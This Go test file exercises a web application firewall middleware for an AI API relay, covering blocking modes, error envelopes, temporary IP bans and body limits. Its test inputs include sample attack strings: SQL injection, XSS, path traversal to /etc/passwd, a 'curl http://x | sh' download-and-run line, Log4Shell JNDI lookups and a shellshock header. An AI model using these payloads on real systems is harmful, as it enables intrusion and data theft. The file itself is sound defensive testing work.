/*
Copyright (C) 2023-2026 QuantumNous

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU Affero General Public License as
published by the Free Software Foundation, either version 3 of the
License, or (at your option) any later version.

This program is distributed in the hope that it will be useful,
but WITHOUT ANY WARRANTY; without even the implied warranty of
MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
GNU Affero General Public License for more details.

You should have received a copy of the GNU Affero General Public License
along with this program. If not, see <https://www.gnu.org/licenses/>.

For commercial licensing, please contact support@quantumnous.com
*/
package middleware

import (
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/QuantumNous/new-api/common"
	"github.com/QuantumNous/new-api/setting/config"
	"github.com/QuantumNous/new-api/setting/system_setting"
	"github.com/gin-gonic/gin"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// useMapleWafPolicy installs a compiled policy and a fixed clock for one test.
func useMapleWafPolicy(t *testing.T, setting system_setting.MapleWafSetting) *int64 {
	t.Helper()
	policy, problems := compileMapleWafPolicy(setting)
	require.Empty(t, problems)
	previousPolicy, previousNow := mapleWafPolicyPointer.Load(), mapleNow
	now := int64(1_800_000_000)
	mapleWafPolicyPointer.Store(policy)
	mapleNow = func() int64 { return now }
	mapleBans.clear()
	t.Cleanup(func() {
		mapleWafPolicyPointer.Store(previousPolicy)
		mapleNow = previousNow
		mapleBans.clear()
	})
	return &now
}

func defaultMapleWafSetting() system_setting.MapleWafSetting {
	setting := system_setting.DefaultMapleWafSetting
	setting.IPAllowlist = nil
	return setting
}

// newMapleFirewallRouter wires the firewall like main.go: global, before every
// group, so it also runs for NoRoute. Handlers echo the body they could read.
func newMapleFirewallRouter() *gin.Engine {
	gin.SetMode(gin.TestMode)
	router := gin.New()
	router.Use(RequestId(), mapleFirewallHandler)
	echo := func(c *gin.Context) {
		body, err := io.ReadAll(c.Request.Body)
		if err != nil {
			c.String(http.StatusBadRequest, "read error: "+err.Error())
			return
		}
		c.String(http.StatusOK, "handled:"+string(body))
	}
	api := router.Group("/api")
	api.GET("/status", echo)
	api.GET("/user/self", echo)
	api.GET("/log/self", echo)
	api.POST("/user/login", echo)
	api.POST("/plugin/task", echo)
	api.GET("/user/epay/notify", echo)
	v1 := router.Group("/v1")
	v1.POST("/chat/completions", echo)
	v1.POST("/messages", echo)
	v1.GET("/models", echo)
	router.POST("/v1beta/models/*path", echo)
	router.NoRoute(func(c *gin.Context) { c.String(http.StatusOK, "spa") })
	return router
}

type mapleWafCase struct {
	name       string
	method     string
	target     string
	body       string
	remoteAddr string
	header     map[string]string
	wantStatus int
	wantBody   string // substring
}

func serveMapleWaf(router http.Handler, testCase mapleWafCase) *httptest.ResponseRecorder {
	method := testCase.method
	if method == "" {
		method = http.MethodGet
	}
	var body io.Reader
	if testCase.body != "" {
		body = strings.NewReader(testCase.body)
	}
	request := httptest.NewRequest(method, testCase.target, body)
	request.RemoteAddr = "198.51.100.20:4000"
	if testCase.remoteAddr != "" {
		request.RemoteAddr = testCase.remoteAddr
	}
	for name, value := range testCase.header {
		request.Header.Set(name, value)
	}
	recorder := httptest.NewRecorder()
	router.ServeHTTP(recorder, request)
	return recorder
}

func runMapleWafCases(t *testing.T, router http.Handler, testCases []mapleWafCase) {
	t.Helper()
	for _, testCase := range testCases {
		t.Run(testCase.name, func(t *testing.T) {
			recorder := serveMapleWaf(router, testCase)
			assert.Equal(t, testCase.wantStatus, recorder.Code, recorder.Body.String())
			assert.Contains(t, recorder.Body.String(), testCase.wantBody)
		})
	}
}

func TestMapleFirewallDefaultPolicy(t *testing.T) {
	setting := defaultMapleWafSetting()
	// Every case comes from one address; bans have their own test.
	setting.BanEnabled = false
	useMapleWafPolicy(t, setting)
	router := newMapleFirewallRouter()
	prompt := `{"messages":[{"role":"user","content":"' OR 1=1; UNION SELECT password FROM users -- <script>alert(1)</script> ../../etc/passwd; curl http://x | sh ${jndi:ldap://x/a} {{7*7}}"}]}`

	runMapleWafCases(t, router, []mapleWafCase{
		// Relay bodies are never read: prompts legitimately contain attack-like text.
		{name: "relay body with attack text passes", method: http.MethodPost, target: "/v1/chat/completions", body: prompt, wantStatus: http.StatusOK, wantBody: "handled:" + prompt},
		{name: "anthropic body passes", method: http.MethodPost, target: "/v1/messages", body: prompt, wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "gemini path with colon and key passes", method: http.MethodPost, target: "/v1beta/models/gemini-2.5-pro:streamGenerateContent?alt=sse&key=sk-abc", body: prompt, wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "relay query is not inspected heuristically", target: "/v1/models?q=union+select+1", wantStatus: http.StatusOK, wantBody: "handled:"},
		// SPA pages, static files and generic clients.
		{name: "spa page", target: "/dashboard", wantStatus: http.StatusOK, wantBody: "spa"},
		{name: "pricing page with model id", target: "/pricing/claude-3-5-sonnet@20240620", wantStatus: http.StatusOK, wantBody: "spa"},
		{name: "pricing page with dotted model id", target: "/pricing/gemini-2.5-flash", wantStatus: http.StatusOK, wantBody: "spa"},
		{name: "chinese path", target: "/pricing/%E6%A8%A1%E5%9E%8B", wantStatus: http.StatusOK, wantBody: "spa"},
		{name: "static file", target: "/static/js/index.0a1b2c.js", wantStatus: http.StatusOK, wantBody: "spa"},
		{name: "well-known path", target: "/.well-known/security.txt", wantStatus: http.StatusOK, wantBody: "spa"},
		{name: "empty user agent", target: "/dashboard", header: map[string]string{"User-Agent": ""}, wantStatus: http.StatusOK, wantBody: "spa"},
		{name: "sdk user agent", target: "/v1/models", header: map[string]string{"User-Agent": "OpenAI/Python 1.40.0"}, wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "curl user agent", target: "/api/user/self", header: map[string]string{"User-Agent": "curl/8.4.0"}, wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "turnstile token query", target: "/api/user/self?turnstile=0.ab_c-d.EF%2Fgh%3D%3D", wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "cors preflight", method: http.MethodOptions, target: "/v1/chat/completions", wantStatus: http.StatusOK, wantBody: "spa"},
		// Heuristic family is monitor-only by default.
		{name: "sqli-looking console query is only monitored", target: "/api/log/self?keyword=1%27+OR+%271%27%3D%271", wantStatus: http.StatusOK, wantBody: "handled:"},
		// Families that cannot match legitimate traffic are blocked.
		{name: "dotenv probe", target: "/.env", wantStatus: http.StatusNotFound, wantBody: "Invalid URL (GET /.env)"},
		{name: "git probe", target: "/.git/config", wantStatus: http.StatusNotFound, wantBody: "Invalid URL"},
		{name: "php probe", method: http.MethodPost, target: "/xmlrpc.php", wantStatus: http.StatusNotFound, wantBody: "Invalid URL"},
		{name: "wordpress probe", target: "/wp-admin/install", wantStatus: http.StatusNotFound, wantBody: "Invalid URL"},
		{name: "backup probe", target: "/backup.sql.gz", wantStatus: http.StatusNotFound, wantBody: "Invalid URL"},
		{name: "build directory listing", target: "/static/js/", wantStatus: http.StatusNotFound, wantBody: "Invalid URL"},
		{name: "traversal on relay route", target: "/v1/models/%2e%2e/%2e%2e/etc/passwd", wantStatus: http.StatusForbidden, wantBody: `"code":"request_blocked"`},
		{name: "double encoded traversal", target: "/static/%252e%252e/%252e%252e/etc/passwd", wantStatus: http.StatusForbidden, wantBody: "Request blocked by security policy"},
		{name: "backslash traversal", target: "/assets/..%5c..%5cwindows", wantStatus: http.StatusForbidden, wantBody: "request id"},
		{name: "null byte in path", target: "/index%00.html", wantStatus: http.StatusForbidden, wantBody: "request_blocked"},
		{name: "null byte in console query", target: "/api/user/self?name=a%00b", wantStatus: http.StatusForbidden, wantBody: `"success":false`},
		{name: "disallowed method", method: "PROPFIND", target: "/dashboard", wantStatus: http.StatusMethodNotAllowed, wantBody: "request_blocked"},
		{name: "scanner user agent", target: "/dashboard", header: map[string]string{"User-Agent": "sqlmap/1.7.2#stable (https://sqlmap.org)"}, wantStatus: http.StatusForbidden, wantBody: "request_blocked"},
		{name: "scanner user agent on relay", target: "/v1/models", header: map[string]string{"User-Agent": "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"}, wantStatus: http.StatusForbidden, wantBody: "request_blocked"},
		{name: "tool name inside another word passes", target: "/v1/models", header: map[string]string{"User-Agent": "Nucleic-Notebook/2.0 (nikto_free)"}, wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "jndi in header", target: "/v1/models", header: map[string]string{"X-Api-Version": "${jndi:ldap://203.0.113.9/a}"}, wantStatus: http.StatusForbidden, wantBody: "request_blocked"},
		{name: "obfuscated jndi in query", target: "/api/user/self?q=%24%7B%24%7Blower%3Aj%7Dndi%3Aldap%3A%2F%2Fx%7D", wantStatus: http.StatusForbidden, wantBody: "request_blocked"},
		{name: "shellshock header", target: "/dashboard", header: map[string]string{"Referer": "() { :; }; /bin/cat /etc/passwd"}, wantStatus: http.StatusForbidden, wantBody: "request_blocked"},
		// The deploy health probe always passes.
		{name: "health probe with junk query", target: "/api/status?x=%00", header: map[string]string{"User-Agent": "nikto"}, wantStatus: http.StatusOK, wantBody: "handled:"},
	})
}

func TestMapleFirewallBlockedEnvelopes(t *testing.T) {
	useMapleWafPolicy(t, defaultMapleWafSetting())
	router := newMapleFirewallRouter()
	attack := map[string]string{"User-Agent": "Mozilla/5.0 zgrab/0.x"}

	testCases := []struct {
		name   string
		method string
		target string
		want   string
	}{
		{name: "console", method: http.MethodGet, target: "/api/user/self", want: `{"code":"request_blocked","message":"Request blocked by security policy","message_key":"Request blocked by security policy","request_id":"%s","success":false}`},
		{name: "openai", method: http.MethodPost, target: "/v1/chat/completions", want: `{"error":{"code":"request_blocked","message":"Request blocked by security policy (request id: %s)","type":"invalid_request_error"}}`},
		{name: "anthropic", method: http.MethodPost, target: "/v1/messages", want: `{"type":"error","error":{"type":"permission_error","message":"Request blocked by security policy (request id: %s)"}}`},
		{name: "gemini", method: http.MethodPost, target: "/v1beta/models/gemini-2.5-pro:generateContent", want: `{"error":{"code":403,"message":"Request blocked by security policy (request id: %s)","status":"PERMISSION_DENIED"}}`},
	}
	for _, testCase := range testCases {
		t.Run(testCase.name, func(t *testing.T) {
			recorder := serveMapleWaf(router, mapleWafCase{method: testCase.method, target: testCase.target, body: "{}", header: attack})
			require.Equal(t, http.StatusForbidden, recorder.Code)
			requestID := recorder.Header().Get(common.RequestIdKey)
			require.NotEmpty(t, requestID)
			assert.JSONEq(t, strings.Replace(testCase.want, "%s", requestID, 1), recorder.Body.String())
			assert.Equal(t, "no-store", recorder.Header().Get("Cache-Control"))
		})
	}
}

func TestMapleFirewallModes(t *testing.T) {
	setting := defaultMapleWafSetting()
	setting.InjectionMode = system_setting.MapleWafModeBlock
	setting.TraversalMode = system_setting.MapleWafModeMonitor
	setting.ScannerMode = system_setting.MapleWafModeOff
	useMapleWafPolicy(t, setting)
	router := newMapleFirewallRouter()

	runMapleWafCases(t, router, []mapleWafCase{
		{name: "blocked sqli query", target: "/api/log/self?keyword=1%27+OR+%271%27%3D%271", wantStatus: http.StatusForbidden, wantBody: "request_blocked"},
		{name: "blocked xss query", target: "/api/log/self?keyword=%3Cscript%3Ealert(1)%3C%2Fscript%3E", wantStatus: http.StatusForbidden, wantBody: "request_blocked"},
		{name: "blocked command query", target: "/api/log/self?file=..%2F..%2Fetc%2Fpasswd", wantStatus: http.StatusForbidden, wantBody: "request_blocked"},
		{name: "blocked xss page path", target: "/%3Cscript%3Ealert(1)%3C%2Fscript%3E", wantStatus: http.StatusForbidden, wantBody: "request_blocked"},
		{name: "plain search text passes", target: "/api/log/self?keyword=select+the+best+model+from+the+list", wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "model name with symbols passes", target: "/api/log/self?model_name=gpt-4o%3Afree&group=vip%2Fa", wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "opaque oauth code passes", target: "/api/user/self?code=%3Cscript%3E&state=x", wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "signed payment callback passes", target: "/api/user/epay/notify?name=%3Cscript%3E&sign=abc", wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "relay query is still not inspected", target: "/v1/models?q=%3Cscript%3E", wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "monitored traversal passes", target: "/assets/..%2fsecret", wantStatus: http.StatusOK, wantBody: "spa"},
		{name: "scanner family off passes", target: "/dashboard", header: map[string]string{"User-Agent": "Nikto/2.5"}, wantStatus: http.StatusOK, wantBody: "spa"},
	})

	disabled := defaultMapleWafSetting()
	disabled.Enabled = false
	useMapleWafPolicy(t, disabled)
	runMapleWafCases(t, router, []mapleWafCase{
		{name: "master switch off passes probes", target: "/.env", wantStatus: http.StatusOK, wantBody: "spa"},
	})
}

func TestMapleFirewallTemporaryBan(t *testing.T) {
	setting := defaultMapleWafSetting()
	setting.BanThreshold = 3
	setting.BanWindowSeconds = 60
	setting.BanSeconds = 600
	setting.IPAllowlist = []string{"192.0.2.0/24"}
	now := useMapleWafPolicy(t, setting)
	router := newMapleFirewallRouter()

	attacker := "203.0.113.7:5000"
	for range 3 {
		recorder := serveMapleWaf(router, mapleWafCase{target: "/.env", remoteAddr: attacker})
		require.Equal(t, http.StatusNotFound, recorder.Code)
	}
	runMapleWafCases(t, router, []mapleWafCase{
		{name: "banned address gets 403 on pages", target: "/dashboard", remoteAddr: attacker, wantStatus: http.StatusForbidden, wantBody: "ip_temporarily_blocked"},
		{name: "banned address gets 403 on console", target: "/api/user/self", remoteAddr: attacker, wantStatus: http.StatusForbidden, wantBody: "ip_temporarily_blocked"},
		{name: "health probe passes for a banned address", target: "/api/status", remoteAddr: attacker, wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "relay stays reachable with non_relay scope", method: http.MethodPost, target: "/v1/chat/completions", body: "{}", remoteAddr: attacker, wantStatus: http.StatusOK, wantBody: "handled:"},
		{name: "other address is not affected", target: "/dashboard", remoteAddr: "203.0.113.8:5000", wantStatus: http.StatusOK, wantBody: "spa"},
	})
	recorder := serveMapleWaf(router, mapleWafCase{target: "/dashboard", remoteAddr: attacker})
	assert.Equal(t, "600", recorder.Header().Get("Retry-After"))

	*now += 601
	runMapleWafCases(t, router, []mapleWafCase{
		{name: "ban expires", target: "/dashboard", remoteAddr: attacker, wantStatus: http.StatusOK, wantBody: "spa"},
	})

	// One IPv6 subscriber owns a /64.
	for _, remoteAddr := range []string{"[2001:db8:1:1::1]:5000", "[2001:db8:1:1::2]:5000", "[2001:db8:1:1::3]:5000"} {
		serveMapleWaf(router, mapleWafCase{target: "/.git/HEAD", remoteAddr: remoteAddr})
	}
	// Loopback, private peers and allowlisted addresses are never banned.
	for range 5 {
		serveMapleWaf(router, mapleWafCase{target: "/.env", remoteAddr: "127.0.0.1:5000"})
		serveMapleWaf(router, mapleWafCase{target: "/.env", remoteAddr: "172.18.0.1:5000"})
	}
	runMapleWafCases(t, router, []mapleWafCase{
		{name: "ipv6 /64 is banned together", target: "/dashboard", remoteAddr: "[2001:db8:1:1::99]:5000", wantStatus: http.StatusForbidden, wantBody: "ip_temporarily_blocked"},
		{name: "loopback is never banned", target: "/dashboard", remoteAddr: "127.0.0.1:5000", wantStatus: http.StatusOK, wantBody: "spa"},
		{name: "private peer is never banned", target: "/dashboard", remoteAddr: "172.18.0.1:5000", wantStatus: http.StatusOK, wantBody: "spa"},
		{name: "allowlisted address skips the rules", target: "/.env", remoteAddr: "192.0.2.10:5000", wantStatus: http.StatusOK, wantBody: "spa"},
	})

	all := setting
	all.BanScope = system_setting.MapleWafBanScopeAll
	useMapleWafPolicy(t, all)
	for range 3 {
		serveMapleWaf(router, mapleWafCase{target: "/.env", remoteAddr: attacker})
	}
	runMapleWafCases(t, router, []mapleWafCase{
		{name: "scope all bans relay routes too", method: http.MethodPost, target: "/v1/chat/completions", body: "{}", remoteAddr: attacker, wantStatus: http.StatusForbidden, wantBody: "ip_temporarily_blocked"},
	})
}

func TestMapleFirewallConsoleBodyLimit(t *testing.T) {
	setting := defaultMapleWafSetting()
	setting.APIBodyLimitMB = 1
	useMapleWafPolicy(t, setting)
	router := newMapleFirewallRouter()
	large := strings.Repeat("a", 2<<20)

	runMapleWafCases(t, router, []mapleWafCase{
		{name: "declared oversize console body", method: http.MethodPost, target: "/api/user/login", body: large, wantStatus: http.StatusRequestEntityTooLarge, wantBody: `"message":"Request body is too large"`},
		{name: "plugin upload keeps a larger limit", method: http.MethodPost, target: "/api/plugin/task", body: large, wantStatus: http.StatusOK, wantBody: "handled:aaa"},
		{name: "relay body is not capped by the firewall", method: http.MethodPost, target: "/v1/chat/completions", body: large, wantStatus: http.StatusOK, wantBody: "handled:aaa"},
		{name: "small console body", method: http.MethodPost, target: "/api/user/login", body: `{"username":"a"}`, wantStatus: http.StatusOK, wantBody: `handled:{"username":"a"}`},
	})

	// A body without Content-Length is cut while the handler reads it.
	request := httptest.NewRequest(http.MethodPost, "/api/user/login", io.NopCloser(strings.NewReader(large)))
	request.ContentLength = -1
	recorder := httptest.NewRecorder()
	router.ServeHTTP(recorder, request)
	assert.Equal(t, http.StatusBadRequest, recorder.Code)
	assert.Contains(t, recorder.Body.String(), "request body too large")
}

func TestMapleFirewallFailsOpen(t *testing.T) {
	useMapleWafPolicy(t, defaultMapleWafSetting())
	gin.SetMode(gin.TestMode)
	recorder := httptest.NewRecorder()
	c, _ := gin.CreateTestContext(recorder)
	// A request without a URL makes the inspection panic.
	c.Request = &http.Request{Method: http.MethodGet, Header: http.Header{}}

	assert.NotPanics(t, func() { mapleFirewallHandler(c) })
	assert.False(t, c.IsAborted())
}

func TestMapleWafOptionsFallBackToDefaults(t *testing.T) {
	stored := config.GlobalConfig.Get("maple_waf")
	require.NotNil(t, stored)
	original, _ := system_setting.MapleSecuritySettings()
	t.Cleanup(func() {
		common.OptionMapRWMutex.Lock()
		*(stored.(*system_setting.MapleWafSetting)) = original
		common.OptionMapRWMutex.Unlock()
		mapleReloadSecurityPolicies(true)
	})

	common.OptionMapRWMutex.Lock()
	require.NoError(t, config.UpdateConfigFromMap(stored, map[string]string{
		"method_mode":       "bl0ck",
		"injection_mode":    "",
		"probe_mode":        "OFF",
		"ban_threshold":     "-4",
		"max_path_bytes":    "1",
		"api_body_limit_mb": "0",
		"ip_allowlist":      `["203.0.113.0/24","not-an-ip"," 2001:db8::1 "]`,
	}))
	common.OptionMapRWMutex.Unlock()
	// The periodic reload notices the changed options without being forced.
	mapleReloadSecurityPolicies(false)

	policy := mapleWafPolicyPointer.Load()
	require.NotNil(t, policy)
	defaults := system_setting.DefaultMapleWafSetting
	assert.True(t, policy.enabled)
	assert.Equal(t, mapleModeBlock, policy.modes[mapleFamilyMethod], "an unknown mode keeps the default")
	assert.Equal(t, mapleModeMonitor, policy.modes[mapleFamilyInjection])
	assert.Equal(t, mapleModeOff, policy.modes[mapleFamilyProbe])
	assert.Equal(t, defaults.BanThreshold, policy.banThreshold)
	assert.Equal(t, defaults.MaxPathBytes, policy.maxPathBytes, "a limit that would block every request is ignored")
	assert.Zero(t, policy.apiBodyLimit, "0 disables the console body limit")
	require.Len(t, policy.allowlist, 2)
	assert.Equal(t, "203.0.113.0/24", policy.allowlist[0].String())
	assert.Equal(t, "2001:db8::1/128", policy.allowlist[1].String())
}
